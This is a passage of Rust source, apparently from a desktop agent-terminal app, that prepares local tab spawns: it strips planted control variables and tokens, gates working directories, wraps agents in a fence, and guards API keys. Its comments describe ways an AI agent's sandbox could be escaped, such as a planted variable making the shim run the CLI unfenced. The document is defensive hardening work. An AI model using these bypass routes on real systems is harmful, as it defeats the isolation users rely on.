//! The launch assembly every local spawn shares (headless owner plan, H1b):
//! what `commands::terminal::pty_spawn` did between receiving a tab's
//! `PtyOptions` and handing them to the PTY — cwd resolution, the
//! backend-authority re-derivation, the O#149 cwd gate, agent-session
//! resume, the fence roots and the fence itself, the root/schedule/help MCP
//! grants, Codex binding, Claude's remote-control and `--name` flags, the
//! docker/ssh wrap and the local tmux wrap — lives here so the Mobile
//! sidecar's headless spawn (`mobile_control::headless::create_tab`, a
//! detached `tmux new-session` through `SessionMux::spawn_detached`)
//! and the window's `pty_spawn` run the very same code. [`prepare`] is
//! `AppHandle`-free; everything it calls already was. The fence stays
//! fail-closed by construction: the same `agent_fence::decide`.
//!
//! [`PreparedLaunch::commit`] is the bookkeeping `pty_spawn` did after a
//! successful spawn; a `PreparedLaunch` dropped without it releases the MCP
//! token and the Codex resume claim, as a failed spawn always did.

use crate::brand::UPPER;
use crate::storage;
use crate::terminal::PtyOptions;

/// The app's own control variables: what tells the agent shim, the tmux
/// wrap and the agent CLIs which scope a tab is, whether it is fenced or the
/// Host session, and which MCP lanes it was granted. Tabtivity sets each one
/// itself, here or in a step [`prepare`] runs; no caller ever sends one (the
/// frontend's own variables are `TAB_UID`, `LOCAL_MODEL` and a Run tab's
/// `PY_*`). A value arriving in `PtyOptions.env` came from a persisted tab
/// layout, so [`prepare`] drops it before it can matter (gap 17): a planted
/// `HOST_SESSION` or `AGENT_FENCE` made the shim exec the real CLI unfenced,
/// a planted `SCOPE` fenced a typed CLI into another scope. The agent-key
/// carriers (`agent_exec::CARRIER_PREFIX`) count as well.
const CONTROL_ENV: &[&str] = &[
    crate::app_env!("AGENT_FENCE"),
    // `AGENT_FENCE`'s twin where there is no fence: planted, it makes the
    // Windows shim hand a shell tab the real CLI in the user's own home.
    crate::services::agent_shim::UNFENCED_ENV,
    crate::app_env!("HOST_SESSION"),
    crate::app_env!("SCOPE"),
    crate::app_env!("PROJECT_DIR"),
    crate::app_env!("TAB_AGENT"),
    crate::app_env!("STATE_DIR"),
    crate::app_env!("HOME"),
    crate::app_env!("PUSH_PREFLIGHT"),
    crate::services::git_hosting::GIT_TOKEN_ENVS[0],
    crate::services::git_hosting::GIT_TOKEN_ENVS[1],
    crate::services::git_hosting::GIT_TOKEN_ENVS[2],
    crate::services::git_hosting::GIT_TOKEN_ENVS[3],
    crate::services::git_hosting::GIT_TOKEN_ENVS[4],
    crate::services::git_hosting::GIT_TOKEN_ENVS[5],
    crate::services::git_hosting::GIT_TOKEN_ENVS[6],
    crate::services::git_hosting::GIT_TOKEN_ENVS[7],
    crate::services::agent_privacy::STAMP_ENV,
    crate::services::root_mcp::TOKEN_ENV,
    crate::services::root_mcp::URL_ENV,
    crate::services::root_mcp::SCHEDULE_TOKEN_ENV,
    crate::services::root_mcp::SCHEDULE_URL_ENV,
    crate::services::root_mcp::GIT_TOKEN_ENV,
    crate::services::root_mcp::GIT_URL_ENV,
    crate::services::root_mcp::COCKPIT_TOKEN_ENV,
    crate::services::root_mcp::COCKPIT_URL_ENV,
    crate::services::root_mcp::HELP_TOKEN_ENV,
    crate::services::root_mcp::HELP_URL_ENV,
    crate::services::root_mcp::MARKUP_TOKEN_ENV,
    crate::services::root_mcp::MARKUP_URL_ENV,
    crate::services::root_mcp::PRINT_TOKEN_ENV,
    crate::services::root_mcp::PRINT_URL_ENV,
    crate::services::root_mcp::WEB_TOKEN_ENV,
    crate::services::root_mcp::WEB_URL_ENV,
    crate::services::root_mcp::TABS_TOKEN_ENV,
    crate::services::root_mcp::TABS_URL_ENV,
];

/// Whether `key` is one of [`CONTROL_ENV`] or a key carrier, in the current
/// spelling or the one an older build wrote, in any letter case: Windows
/// environment names are case-insensitive (`portable_pty` folds them there),
/// so a planted `tabtivity_host_session` is the same variable.
pub(crate) fn is_control_env(key: &str) -> bool {
    let key = key.to_ascii_uppercase();
    let pair = crate::brand::PAIR;
    let current = pair
        .renamed()
        .then(|| pair.legacy.env_prefix())
        .and_then(|old| key.strip_prefix(old.as_str()).map(|name| pair.cur.env_name(name)));
    let key = current.as_deref().unwrap_or(&key);
    key.starts_with(crate::services::agent_exec::CARRIER_PREFIX) || CONTROL_ENV.contains(&key)
}

/// Remove every control variable from an incoming `env`; returns the names
/// removed, sorted (names only — a value may be a token).
fn strip_control_env(env: &mut std::collections::HashMap<String, String>) -> Vec<String> {
    let mut dropped: Vec<String> = env.keys().filter(|k| is_control_env(k)).cloned().collect();
    for key in &dropped {
        env.remove(key);
    }
    dropped.sort();
    dropped
}

/// Set the tab's `SCOPE` and, when it has one, its `PROJECT_DIR` — always
/// Tabtivity's value, never one the tab brought.
fn set_scope_env(env: &mut std::collections::HashMap<String, String>, scope: String, project_dir: Option<&str>) {
    env.insert(crate::app_env!("SCOPE").into(), scope);
    if let Some(root) = project_dir.filter(|root| !root.is_empty()) {
        env.insert(crate::app_env!("PROJECT_DIR").into(), root.into());
    }
}

/// Read the global `agent_remote_control` setting, defaulting ON when the
/// settings file or key is absent. A cheap per-spawn JSON read (spawns are
/// infrequent), kept here so the spawn path has no `AppHandle` dependency.
fn settings_agent_remote_control() -> bool {
    let path = storage::settings_path();
    if !path.exists() {
        return crate::schema::Settings::default().agent_remote_control();
    }
    storage::read_json::<crate::schema::Settings>(&path)
        .map(|s| s.agent_remote_control())
        .unwrap_or(true)
}

/// The API proxy's token and base URL (`agent_api_keys`, `api_proxy`) for an
/// unfenced local agent (the Host session, a fence-less platform), where
/// `opts.cmd` is still the CLI. A fenced spawn gets them inside
/// `agent_fence`'s wrap. On Linux and macOS the token goes in under its
/// carrier, and `agent_exec` in front of the CLI maps it (the Host session is
/// tmux-wrapped like any agent tab); on Windows under the CLI's own name.
fn inject_api_keys(opts: &mut PtyOptions, scope_id: &str) -> Result<(), String> {
    // A local-models-only project's tab gets no key of any kind
    // (`services::agent_privacy`).
    if crate::services::agent_privacy::stamped(opts) {
        return Ok(());
    }
    // A hosted server's administrator's key (the Host session), checked
    // against the keeper's offer: a withdrawn key fails the spawn.
    let admin = crate::services::server::agent_keys::admin_for_spawn(&opts.cmd)?;
    let (tab, tmux) = (opts.id.clone(), crate::services::api_proxy::tmux_binding(opts.tmux_session.as_deref()));
    let binding = crate::services::agent_api_keys::Binding { tab: &tab, scope: scope_id, tmux: tmux.as_deref() };
    crate::services::agent_api_keys::inject_launch(opts, admin, binding);
    // Claude's long-lived token where no shared login holds one.
    if admin.is_none() {
        crate::services::claude_token::inject_launch(opts);
    }
    // Claude's trace spans as a token source (experimental, off by default).
    crate::services::claude_otel::inject_launch(opts, scope_id);
    #[cfg(unix)]
    crate::services::agent_exec::wrap(opts)?;
    Ok(())
}

/// An API key never rides a tmux argv. tmux older than 3.2 has no
/// `new-session -e`, so a tmux-wrapped tab's secrets would be on the
/// world-readable client argv (#864); a long-lived provider key is not
/// accepted there. Drop every key carrier — the CLI falls back to its own
/// login. Every one: a carrier is only ever Tabtivity's injection (a CLI's
/// own name is the user's, and is not touched here), so one the tab brought
/// itself would have no business riding the argv either. The `agent_exec`
/// step may still be in front of the command; with nothing to map it only
/// execs. Names only in the log. On a hosted server a proxy token is never
/// dropped silently — a CLI on the administrator's key has no login in its
/// home to fall back to — so such a spawn fails naming the way back (the
/// server's tmux must be 3.2 or newer).
#[cfg(unix)]
fn drop_api_keys_for_old_tmux(opts: &mut PtyOptions) -> Result<(), String> {
    if opts.tmux_session.is_none()
        || !crate::services::tmux_local::tmux_available()
        || crate::services::tmux_local::tmux_supports_session_env()
    {
        return Ok(());
    }
    // A server user cannot update the server's tmux.
    let update = if crate::services::server::is_server() { "ask the administrator to update tmux" } else { "update tmux" };
    // OpenCode's inline config points it at the proxy whether or not the
    // token arrives: started without one, every request would be refused.
    if crate::services::agent_api_keys::opencode_routed(&opts.env) {
        return Err(format!("OpenCode API keys need tmux 3.2 or newer to keep the proxy token off argv; {update} or select its own login in Manage CLIs → API keys"));
    }
    if opts.env.contains_key(crate::services::agent_api_keys::OPENAI_CARRIER) {
        return Err(format!("Codex API keys need tmux 3.2 or newer to keep the proxy token off argv; {update} or select its own login in Manage CLIs → API keys"));
    }
    let dropped = drop_carriers(&mut opts.env);
    if dropped.is_empty() {
        return Ok(());
    }
    if crate::services::server::is_server() {
        return Err(format!(
            "an API key ({}) needs tmux 3.2 or newer on this server, which keeps its token off the tmux argv; ask the administrator to update tmux, or switch to your own login in Settings → Manage CLIs",
            dropped.join(", ")
        ));
    }
    eprintln!(
        "launch_prep: tmux < 3.2 cannot keep {} off its argv; tab '{}' starts without it",
        dropped.join(", "),
        opts.id
    );
    Ok(())
}

/// Remove every `agent_exec` carrier from `env`, and the proxy base URL that
/// rode beside a proxy token's carrier (a CLI pointed at the proxy without
/// its token would send its own login there and be refused); returns their
/// names, sorted.
#[cfg(any(unix, test))]
fn drop_carriers(env: &mut std::collections::HashMap<String, String>) -> Vec<String> {
    // The trace exporter's other variables go with its bearer: an exporter
    // without its token would only be refused.
    crate::services::claude_otel::drop_with_carrier(env);
    let carriers: Vec<String> = env
        .keys()
        .filter(|k| k.starts_with(crate::services::agent_exec::CARRIER_PREFIX))
        .cloned()
        .collect();
    let mut dropped = carriers.clone();
    for carrier in &carriers {
        env.remove(carrier);
        if let Some((base, provider)) = crate::services::agent_api_keys::base_of_carrier(carrier) {
            if env.get(base).is_some_and(|v| crate::services::api_proxy::is_proxy_base(v, provider)) {
                env.remove(base);
                dropped.push(base.to_string());
            }
        }
    }
    dropped.sort();
    dropped
}

/// Whether this `claude` spawn runs here, as a session, on an Anthropic key
/// through the API proxy: the user's stored one (`agent_api_keys::keyed`:
/// the tab's API pick or Claude switched on in Manage CLIs → API keys, the
/// proxy running, a key saved) or a hosted server administrator's that this
/// user chose for Claude (#2389) — in a local, non-container, non-local-model
/// tab. Reads the keychain (once, then the proxy's cache) only when the key
/// applies to this tab.
fn local_claude_keyed(opts: &PtyOptions, remote_agent_run: bool) -> bool {
    if remote_agent_run || opts.sandbox || crate::services::agent_api_keys::is_local_model(opts) {
        return false;
    }
    let settings: crate::schema::Settings =
        storage::read_json(&storage::settings_path()).unwrap_or_default();
    let admin = crate::services::server::is_server()
        && crate::services::agent_api_keys::cli_of(&opts.cmd) == Some("claude")
        && crate::services::server::agent_keys::chosen_in(&storage::state_dir()).contains("claude");
    admin || crate::services::agent_api_keys::keyed(&opts.cmd, opts.api_key, &settings)
}

/// Whether Claude agent tabs of `project_id` should spawn with
/// `--remote-control` (O#59): a project's own override, from the
/// `projects.json` entry's flattened `extra["remote_control"]` — like
/// `services::sandbox`'s spec reads, the state-dir mirror is the ONLY trusted
/// copy, never `project.json` (inside the project tree, and a container's own
/// rw mount). Absent project id, missing entry, or an absent/unparseable
/// override falls back to the global setting.
fn resolve_agent_remote_control(project_id: Option<&str>) -> bool {
    let list = crate::services::remote::projects().unwrap_or_default();
    agent_remote_control_effective(&list, project_id, settings_agent_remote_control())
}

/// The pure O#59 decision, split out of [`resolve_agent_remote_control`] so it
/// is testable with an in-memory `ProjectsList` — no `state_dir()`/env
/// isolation needed. A project's own `remote_control` override wins; absent
/// project id, missing entry, or a non-bool/absent value falls back to
/// `global_default`.
fn agent_remote_control_effective(
    list: &[crate::schema::projects::ProjectEntry],
    project_id: Option<&str>,
    global_default: bool,
) -> bool {
    let Some(id) = project_id else {
        return global_default;
    };
    let Some(entry) = list.iter().find(|p| p.id == id) else {
        return global_default;
    };
    entry
        .extra
        .get("remote_control")
        .and_then(|v| v.as_bool())
        .unwrap_or(global_default)
}

/// Whether `cwd` sits inside `allowed`, compared component-wise (`Path::starts_with`)
/// so a sibling directory sharing a prefix (`…/proj2` vs `…/proj`) is never
/// mistaken for nesting. O#149's hard gate: mirrors `services::sandbox::cwd_is_within`
/// in shape, kept as a separate function because that one only ever *classifies*
/// a docker mount as rw/ro, while this one refuses the spawn outright.
/// Run a home preparation on the blocking pool. `agent_home::prepare_*_home`
/// is synchronous fs work — the home's directory listings, the Tabtivity-wide
/// layer's copy/merge pass, the login links, and on a fresh home the
/// transcript copies — and at launch every restored tab runs it at once, on
/// the tokio workers that also carry the window's other commands and the
/// remote dials. `spawn_blocking` keeps those workers free; `what` names the
/// home in the error, and a panic inside comes back as an error rather than
/// taking the worker down. Needs a tokio runtime, which every caller of
/// [`prepare`] (the window's command, the sidecar's headless spawn) has.
async fn home_off_thread<F>(what: &str, prepare: F) -> Result<crate::services::agent_home::PreparedHome, String>
where
    F: FnOnce() -> std::io::Result<crate::services::agent_home::PreparedHome> + Send + 'static,
{
    match tokio::task::spawn_blocking(prepare).await {
        Ok(Ok(home)) => Ok(home),
        Ok(Err(e)) => Err(format!("{what}: {e}")),
        Err(e) => Err(format!("{what}: {e}")),
    }
}

/// The home a local agent spawn of `scope_id` runs in: the scope's own, or
/// for a local-model tab its local-model home (`PtyOptions::local_model`).
/// Prepared off the async worker ([`home_off_thread`]).
async fn prepare_agent_home(
    scope_id: &str,
    roots: &[std::path::PathBuf],
    local_model: bool,
) -> Result<crate::services::agent_home::PreparedHome, String> {
    let scope_id = scope_id.to_string();
    let roots = roots.to_vec();
    home_off_thread("Agent home", move || {
        if local_model {
            crate::services::agent_home::prepare_local_model_home(&scope_id, &roots)
        } else {
            crate::services::agent_home::prepare_scope_home(&scope_id, &roots)
        }
    })
    .await
}

/// A runtime Codex tab's provider block and catalog
/// (`local_runtime::launch::CodexRuntime`), placed in the local-model home the
/// spawn just got (`agent_home::place_codex_runtime`, after the home's own
/// preparation, so the `agent_global` merge cannot have the last word), and
/// the catalog named on the argv as the process will see it: inside the Linux
/// fence the home sits at the user's home path, elsewhere `HOME` points at it.
/// A path, never an address (decision 8). Refuses the spawn when it cannot be
/// written: the tab would otherwise reach no runtime at all.
async fn place_codex_runtime(
    opts: &mut PtyOptions,
    home: &std::path::Path,
    codex: Option<&crate::services::local_runtime::launch::CodexRuntime>,
) -> Result<(), String> {
    let Some(codex) = codex.cloned() else { return Ok(()) };
    let at = home.to_path_buf();
    let placed = tokio::task::spawn_blocking(move || {
        crate::services::agent_home::place_codex_runtime(&at, &codex, &|id| crate::services::local_runtime::runtime_for(id).is_ok())
    })
    .await;
    let rel = match placed {
        Ok(Ok(rel)) => rel,
        Ok(Err(e)) => return Err(format!("Codex on a local runtime: {e}")),
        Err(e) => return Err(format!("Codex on a local runtime: {e}")),
    };
    let visible = if cfg!(target_os = "linux") { crate::paths::home_dir() } else { home.to_path_buf() };
    opts.args.extend(crate::services::local_drivers::catalog_arg_pair(&visible.join(rel)));
    Ok(())
}

/// Claude's folder trust for the box roots this spawn passes with `--add-dir`
/// (`agent_home::trust_claude_added_dirs`), off the async worker: it waits on
/// the home's preparation lock. Not written, the spawn still runs; Claude then
/// asks about each folder as before.
async fn trust_added_box_roots(cli: &str, home: &std::path::Path, dirs: &[std::path::PathBuf]) {
    if cli != "claude" || dirs.is_empty() {
        return;
    }
    let (home, dirs) = (home.to_path_buf(), dirs.to_vec());
    let written = tokio::task::spawn_blocking(move || crate::services::agent_home::trust_claude_added_dirs(&home, &dirs)).await;
    match written {
        Ok(Ok(())) => {}
        Ok(Err(e)) => eprintln!("launch_prep: trust the box roots for Claude: {e}"),
        Err(e) => eprintln!("launch_prep: trust the box roots for Claude: {e}"),
    }
}

/// Whether a spawn's Ollama listener is judged by its owner before the agent
/// starts: a local-model agent on a hosted server (`local_model_run`: a
/// local-model tab or a local assistant profile, not a remote run). Its CLI
/// talks to the shared Ollama on loopback itself, sending every prompt and the
/// project files it reads, and takes the answers as the model's — so while
/// the administrator's Ollama is down, another account that bound its port
/// would read this user's agent and steer its tool calls. The daemon's own
/// Ollama requests are judged the same way (`ollama_client::owner_gate`);
/// the desktop leaves this to those gates. Pure.
fn local_model_spawn_judged(server: bool, local_model_run: bool) -> bool {
    server && local_model_run
}

/// The loopback Ollama this process is configured for is held by an
/// acceptable owner, or by nobody (the CLI's own connect then fails plainly);
/// otherwise the spawn is refused with the owner check's reason.
fn local_model_listener_ok() -> Result<(), String> {
    let addr = crate::services::ollama_client::ollama_addr()?;
    crate::services::ollama_client::owner_gate(&addr).map_err(|why| format!("Local model not started: {why}"))
}

/// What the assistant gate decided about one spawn ([`assistant_gate`]).
#[derive(Debug)]
struct AssistantPlan {
    launch: crate::services::assistant::AssistantLaunch,
    /// The chat's uid, `<UPPER>_TAB_UID`: the tab's launch id and its
    /// folder's name. Uuid-shaped, checked.
    uid: String,
    chat_dir: std::path::PathBuf,
    /// The chat's folder was there before this spawn: a second spawn of it.
    chat_dir_existed: bool,
}

/// Whether the experimental `assistant` flag is on (`Settings::assistant_enabled`),
/// read per spawn; a missing or unreadable `settings.json` is off.
fn settings_assistant_enabled() -> bool {
    storage::read_json::<crate::schema::Settings>(&storage::settings_path())
        .map(|s| s.assistant_enabled())
        .unwrap_or(false)
}

/// Create the chat's folder private to the user, and say whether it was there.
/// A link or a non-directory in its place is refused: the chat folder is
/// writable from inside its fence, and a spawn must not start in,
/// or create things through, a folder a fenced process pointed elsewhere.
fn ensure_chat_dir(state_dir: &std::path::Path, uid: &str) -> Result<(std::path::PathBuf, bool), String> {
    let dir = crate::services::assistant::chat_dir(state_dir, uid).map_err(|r| r.to_string())?;
    let existed = match std::fs::symlink_metadata(&dir) {
        Ok(meta) if meta.is_dir() => true,
        Ok(_) => return Err(format!("{} chat folder is not a folder", crate::brand::ASSISTANT_NAME)),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => false,
        Err(e) => return Err(format!("{} chat folder: {e}", crate::brand::ASSISTANT_NAME)),
    };
    if !existed {
        crate::services::agent_home::create_private_dir(&dir)
            .map_err(|e| format!("create {} chat folder: {e}", crate::brand::ASSISTANT_NAME))?;
    }
    Ok((dir, existed))
}

/// The assistant scope's gate, run right after the control variables are
/// stripped (plan "Call sites", rows 1-3). `Ok(None)` for every spawn that is
/// not an assistant chat; for a chat, the options are rewritten to what a
/// chat is and nothing else, whatever the caller sent:
///
/// - the scope id and the launch go together: `project_id == "assistant"`
///   needs `PtyOptions.assistant`, and `assistant` needs that exact id (so a
///   plain shell in the scope is refused too, and a reserved id in another
///   spelling never reaches the registry lookups below);
/// - it is refused while the experimental flag is off, for a launch
///   [`validate_launch`](crate::services::assistant::validate_launch) refuses,
///   for a `TAB_UID` that is not uuid-shaped, and for anything that would make
///   the chat remote, a login, the Host session or an attach;
/// - `cwd` is the chat's folder, built by the backend (`chat_dir`, created
///   private); `env` is the tab's uid and nothing else; `cmd` and `args` are
///   placeholders until [`assemble_assistant_launch`]; `sandbox` and
///   `local_only` are forced, `agent` is set and `local_model` follows the
///   profile; the schedule binding and host-bound marker are cleared.
fn assistant_gate(opts: &mut PtyOptions, state_dir: &std::path::Path, enabled: bool) -> Result<Option<AssistantPlan>, String> {
    let name = crate::brand::ASSISTANT_NAME;
    let scope = opts.project_id.as_deref();
    let reserved = scope.is_some_and(storage::is_reserved_scope);
    let in_scope = scope == Some(storage::ASSISTANT_SCOPE);
    if reserved && !in_scope {
        return Err(format!("terminal: refusing to spawn tab '{}': the scope id is reserved", opts.id));
    }
    let Some(launch) = opts.assistant.clone() else {
        if in_scope {
            return Err(format!("terminal: refusing to spawn tab '{}': a {name} tab needs its launch", opts.id));
        }
        return Ok(None);
    };
    if !in_scope {
        return Err(format!("terminal: refusing to spawn tab '{}': a {name} launch belongs to the {name} scope only", opts.id));
    }
    if !enabled {
        if crate::services::server::is_server() {
            return Err(format!("{name} is not offered on this server yet; use it in the desktop app"));
        }
        return Err(format!("{name} is switched off in Settings \u{2192} Experimental"));
    }
    crate::services::assistant::validate_launch(&launch).map_err(|r| r.to_string())?;
    let uid = opts
        .env
        .get(crate::app_env!("TAB_UID"))
        .filter(|uid| crate::services::agent_session::is_uuid_shaped(uid))
        .cloned()
        .ok_or_else(|| crate::services::assistant::Refusal::BadUid.to_string())?;
    if opts.host_session || opts.remote_host_id.is_some() || opts.login.is_some() || opts.tmux_attach.is_some() {
        return Err(format!("terminal: refusing to spawn tab '{}': not a plain local {name} chat", opts.id));
    }
    let (chat_dir, chat_dir_existed) = ensure_chat_dir(state_dir, &uid)?;
    // The web lane finds the chat's attachment record by this tab id (gap 78).
    crate::services::assistant_attach::note_chat(&opts.id, &uid, launch.cli.takes_pasted_pictures());
    opts.cwd = chat_dir.to_string_lossy().into_owned();
    opts.env = std::collections::HashMap::from([(crate::app_env!("TAB_UID").to_string(), uid.clone())]);
    opts.cmd = launch.cli.bin().to_string();
    opts.args = Vec::new();
    opts.sandbox = false;
    opts.local_only = true;
    opts.agent = true;
    opts.local_model = launch.cli.is_local();
    opts.schedule_target_id = None;
    opts.host_bound_uid = None;
    // The caller's tmux name is never used: `new-session -A -s <name>` attaches
    // to ANY existing session of that name (a shell tab's, say). A chat that
    // persists gets the name its uid derives; one that doesn't stays unwrapped.
    if opts.tmux_session.is_some() {
        opts.tmux_session = Some(crate::services::assistant::tmux_session_for(&uid));
    }
    Ok(Some(AssistantPlan { launch, uid, chat_dir, chat_dir_existed }))
}

/// Build the chat's `cmd`, `args` and `env` from its launch
/// ([`assistant::launch_line`](crate::services::assistant::launch_line)),
/// after `grant_lanes` put the web and help lanes' variables in `opts.env`, and resolve
/// the session the way every agent tab does. `home` is the prepared assistant
/// home; `provider` the local OpenCode provider config.
///
/// `reattach_url`: the web lane's url when the launch only reattaches the
/// chat's surviving session (`root_mcp_mark::Reattach`, anything but a
/// create). Such a launch is granted no lane (its running CLI keeps the one it
/// started with, and tmux ignores the new command), so a local profile would
/// otherwise refuse with `Refusal::NoLane` and the chat could not be reopened.
/// The url only fills the ignored command line; no token is named or minted.
///
/// The resolver replaces a Codex tab's whole argv with `resume <id>` when it
/// has a session to resume, so Codex resolves with an empty argv and the pinned
/// arguments go in front of whatever it answers (a global `-c` before the
/// subcommand, as the MCP lanes' do). Claude's `--session-id` becomes
/// `--resume` in place.
fn assemble_assistant_launch(
    opts: &mut PtyOptions,
    plan: &AssistantPlan,
    home: &std::path::Path,
    provider: Option<&str>,
    reattach_url: Option<&str>,
) -> Result<Option<crate::services::codex_bind::ResumeClaim>, String> {
    assemble_assistant_launch_with(opts, plan, home, provider, reattach_url, &crate::services::agent_session::resolve_agent_session_bounded)
}

/// [`assemble_assistant_launch`] with the session resolver given, so a test
/// can say what a resumable session looks like.
fn assemble_assistant_launch_with(
    opts: &mut PtyOptions,
    plan: &AssistantPlan,
    home: &std::path::Path,
    provider: Option<&str>,
    reattach_url: Option<&str>,
    resolve: &dyn Fn(PtyOptions) -> PtyOptions,
) -> Result<Option<crate::services::codex_bind::ResumeClaim>, String> {
    use crate::services::assistant::{help_url_from_env, launch_line, AssistantCli, LaneGrant, LaunchCtx};
    let lane = LaneGrant::from_env(&opts.env)
        .or_else(|| reattach_url.map(|url| LaneGrant { url: url.to_string(), token: String::new() }));
    let help = help_url_from_env(&opts.env);
    // The home as the process sees it: the fence binds the agent home at the
    // user's home path on Linux; elsewhere `HOME` points at the home itself.
    let visible_home = if cfg!(target_os = "linux") { crate::paths::home_dir() } else { home.to_path_buf() };
    let ctx = LaunchCtx {
        tab_uid: &plan.uid,
        chat_dir_existed: plan.chat_dir_existed,
        home,
        lane: lane.as_ref(),
        help: help.as_deref(),
        visible_home: &visible_home,
        opencode_provider: provider,
    };
    let spawn = launch_line(&plan.launch, &ctx).map_err(|r| r.to_string())?;
    opts.cmd = spawn.cmd;
    opts.env.extend(spawn.env);
    let pinned = spawn.args;
    let mut claim = None;
    match plan.launch.cli {
        AssistantCli::Codex => {
            opts.args = Vec::new();
            *opts = resolve(opts.clone());
            claim = crate::services::codex_bind::reserve_resume(opts);
            let resumed = std::mem::take(&mut opts.args);
            opts.args = pinned.into_iter().chain(resumed).collect();
        }
        _ => {
            opts.args = pinned;
            *opts = resolve(opts.clone());
        }
    }
    Ok(claim)
}

fn cwd_within(cwd: &str, allowed: &std::path::Path) -> bool {
    let path = std::path::Path::new(cwd);
    // `..` and `.` make the lexical compare lie (`<root>/../elsewhere`).
    if crate::services::sandbox::has_dot_segment(cwd) {
        return false;
    }
    if !path.starts_with(allowed) {
        return false;
    }
    // A link inside the project (agent-writable) can lead anywhere: where both
    // exist, the resolved paths must agree too.
    // A cwd not made yet is judged by its deepest folder that exists.
    let real = path.ancestors().find_map(|a| a.canonicalize().ok());
    match (real, allowed.canonicalize()) {
        (Some(real), Ok(root)) => real.starts_with(root),
        _ => true,
    }
}

/// Select the scope's root independently of a tab's working subdirectory.
fn scope_root_for<'a>(local: &'a str, remote: Option<&'a str>, mirror: &'a str, box_folder: Option<&'a str>, local_only: bool) -> &'a str {
    if let Some(folder) = box_folder { folder }
    else if let Some(remote) = remote { if local_only { mirror } else { remote } }
    else { local }
}

/// Where a project's tabs are pinned, by its record in the state-dir
/// `projects.json`: nowhere (a local or plain Remote project), to the host (a
/// remote-only project keeps no local copy), or into its VM (remote-only plus
/// the boot, `docs/vm_projects_plan.md`).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Pin {
    None,
    RemoteOnly,
    Vm,
}

impl Pin {
    /// The pin of a project whose primary spec is `spec` (`None`: local). A VM
    /// spec pins as a VM however its `remote_only` reads.
    fn of(spec: Option<&crate::schema::project::RemoteSpec>) -> Pin {
        match spec {
            Some(spec) if crate::services::vm::is_vm_spec(spec) => Pin::Vm,
            Some(spec) if spec.is_remote_only() => Pin::RemoteOnly,
            _ => Pin::None,
        }
    }
}

/// The pinned tiers' spawn-refusal decision, pure so the no-local-fallback
/// guard is testable. A pinned project has no tree on this machine, so a
/// `local_only` spawn is refused outright, never downgraded:
/// - a VM project refuses it as the untrusted agent stepping outside the
///   boundary, and a spawn while the VM is down (`running` false) refuses with
///   the `{UPPER}_VM_DOWN` sentinel rather than falling back to a host shell;
/// - a remote-only project refuses it with the `{UPPER}_REMOTE_ONLY` sentinel
///   (`remote::remote_only_refusal`). `local_agent` (local-model) tabs are
///   always `local_only`, so they are refused here too.
///
/// `None` (spawn proceeds) for an unpinned project and for a host spawn.
fn pinned_spawn_refusal(pin: Pin, running: bool, local_only: bool, tab_id: &str) -> Option<String> {
    match pin {
        Pin::None => None,
        Pin::Vm if local_only => Some(
            "This project lives inside its VM — tabs never run on the host. \
             Open the tab on the VM instead."
                .to_string(),
        ),
        Pin::Vm if !running => Some(format!(
            "{UPPER}_VM_DOWN: the VM for this project is not running; tab '{tab_id}' was not spawned. Boot the VM (activate the project or click its lamp) and retry."
        )),
        Pin::Vm => None,
        Pin::RemoteOnly if local_only => Some(crate::services::remote::remote_only_refusal(&format!(
            "tab '{tab_id}' would run on this computer, but this project keeps no local copy. Open the tab on the host instead."
        ))),
        Pin::RemoteOnly => None,
    }
}

/// A remote-only project's tab on a **synced-copy** worker (`sync_code &&
/// !shared_fs`): that copy was fed from the mirror the project no longer keeps
/// (a Remote → Remote-only conversion leaves such workers behind, and a tab
/// saved on one would restore there), so it would run on stale or missing
/// code. Refused with the `{UPPER}_REMOTE_ONLY` sentinel, like adding such a
/// worker (`add_compute_host`). A shared-filesystem worker, or one with code
/// sync off (the user's own tree), runs as before (D4). Pure.
fn synced_worker_spawn_refusal(
    pin: Pin,
    host: Option<&crate::schema::project::ComputeHost>,
    tab_id: &str,
) -> Option<String> {
    let host = host?;
    (pin == Pin::RemoteOnly && host.sync_code && !host.shared_fs).then(|| {
        crate::services::remote::remote_only_refusal(&format!(
            "tab '{tab_id}' would run on {}, whose copy of the code came from the local copy this project no longer keeps. \
             Open the tab on the primary host or a shared-filesystem machine.",
            host.display_label()
        ))
    })
}

/// The folder a `local_only` tab of the remote project `entry` runs in — its
/// local copy, created when missing — or `None` when the project keeps none
/// (a remote-only project: [`pinned_spawn_refusal`] has refused such a spawn
/// already, and nothing here may mint the default mirror folder for it).
fn local_tab_mirror(entry: &crate::schema::projects::ProjectEntry, state_dir: &std::path::Path) -> Option<std::path::PathBuf> {
    let mirror = crate::services::remote::local_copy_in(entry, state_dir)?;
    let _ = std::fs::create_dir_all(&mirror);
    Some(mirror)
}

/// What [`prepare`] hands back: the rewritten options, ready for the PTY (or
/// a detached tmux client), and the bookkeeping to keep once the process
/// exists.
pub struct PreparedLaunch {
    pub opts: PtyOptions,
    /// The tab's previous process died mid-turn (`agent_turn::bind_tab`).
    pub interrupted: bool,
    /// The tab's previous process left its turn finished (`agent_turn::LeftTurn`).
    pub resting: bool,
    /// The tab's process still runs mid-turn (a reattach): the state its
    /// hooks last wrote, `working` or `decision` (`agent_turn::LeftTurn::live`).
    pub live_turn: Option<crate::services::agent_turn::TurnState>,
    /// Destination bound to this spawn before its working directory is rewritten.
    pub drop_dir: Option<crate::terminal::DropTarget>,
    /// The key the window names the tab's checkpoints by
    /// (`checkpoints::bind`), `None` when it has none. Only the window gets
    /// it; it is never in the agent's environment.
    pub checkpoint_key: Option<String>,
    /// The tab runs an AI ([`is_ai_spawn`]): while the AI switch is off its
    /// input is refused (`commands::terminal::pty_write`).
    pub ai: bool,
    /// The launch may only *attach* to its live session, never create one:
    /// let through the AI switch as a rejoin, or found alive in the Windows
    /// session host after its setting was turned off
    /// (`session_host::route::on_live_probe`). The Windows host spawn sends
    /// `Attach` alone (`terminal::spawn_pty_attach_only`).
    pub host_attach_only: bool,
    /// The launch reattached a session whose agent holds Tabtivity MCP
    /// credentials nobody honours any more (`root_mcp_mark::Reattach::Stale`):
    /// nothing was minted for it, its tools do not answer, and the tab is
    /// flagged ([`crate::services::root_mcp::tab_stale`]). The window's
    /// `pty_spawn` answers it as `mcpStale`.
    pub mcp_stale: bool,
    /// The launch reattached a session whose agent still holds a working grant
    /// and re-keyed it to this PTY id ([`crate::services::root_mcp::TokenStore::adopt`]).
    mcp_adopted: bool,
    /// A session this launch creates, with the stamp it gets: noted into the
